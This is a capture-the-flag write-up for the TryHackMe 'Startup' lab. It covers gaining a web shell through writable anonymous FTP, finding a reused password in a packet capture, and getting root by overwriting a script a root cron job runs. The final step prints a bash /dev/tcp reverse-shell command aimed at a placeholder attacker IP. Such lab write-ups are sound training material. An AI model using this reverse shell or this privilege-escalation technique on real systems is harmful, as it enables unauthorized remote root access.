# Startup (TryHackMe)

Writable anonymous FTP to a web shell, a password recovered from a packet capture, then a root cron job that runs a script I could write to.

| | |
|---|---|
| Room | [tryhackme.com/room/startup](https://tryhackme.com/room/startup) |
| Difficulty | Easy |
| Date | 2025-10-23 |
| Techniques | full-port nmap, anonymous FTP upload, web shell, pcapng analysis, password reuse, cron job abuse via a writable script |

---

## Recon

```bash
nmap -sV -sC -Pn -p- --min-rate=1000 -n <target> -oN fullscan.txt
```

```text
PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    Apache httpd 2.4.18 ((Ubuntu))
```

FTP accepts the user `ftp` with no password. `notice.txt` mentions a user, Maya. The nmap scripts also flag the `ftp` directory as writable (`[NSE: writeable]`).

## Foothold

If the web server serves that FTP directory, an uploaded reverse shell can be executed from the browser. It does: the upload goes up over FTP, opening it on the web server runs it, and that gives a shell as `www-data`.

## Lateral movement: www-data to lennie

- `/recipe.txt` answers the room's question (the soup's secret ingredient).
- There's a user `lennie` in `/home`, but I can't access their folder.
- The `/incidents` directory has a `.pcapng` capture. I pushed it out through the FTP server and opened it on my attacker machine.

In the capture, someone runs `sudo -l` as `www-data` and types a password that fails. It looked too specific to be a random mistype. My guess was they meant it for another user, and the only other user around was `lennie`.

`su lennie` with that password works. The user flag is in lennie's home.

## Privilege escalation: lennie to root

Lennie's `scripts` folder has:

```text
-rwxr-xr-x 1 root   root   77 Nov 12  2020 planner.sh
-rw-r--r-- 1 root   root    1 Oct 23 20:17 startup_list.txt
```

`startup_list.txt` had been modified a few minutes earlier, so something was running on a schedule, probably a root cron job. `planner.sh` writes to `startup_list.txt` and then runs `/etc/print.sh`, which lennie can write to:

```text
-rwx------ 1 lennie lennie 40 Oct 23 19:57 /etc/print.sh
```

Overwrite it with a reverse shell, start a listener, and wait for the job to run:

```bash
echo "sh -i >& /dev/tcp/<attacker-ip>/4242 0>&1" > /etc/print.sh
```

The next run connects back as root.

## What I learned

- Check whether anonymous FTP is writable. If the web server serves that folder, it's a way to run code.
- Packet captures left on a box often contain credentials, even failed attempts.
- A file with a fresh timestamp that you didn't touch means something scheduled is running. Follow what it calls.

Flags and the recovered password are redacted so the room isn't spoiled.
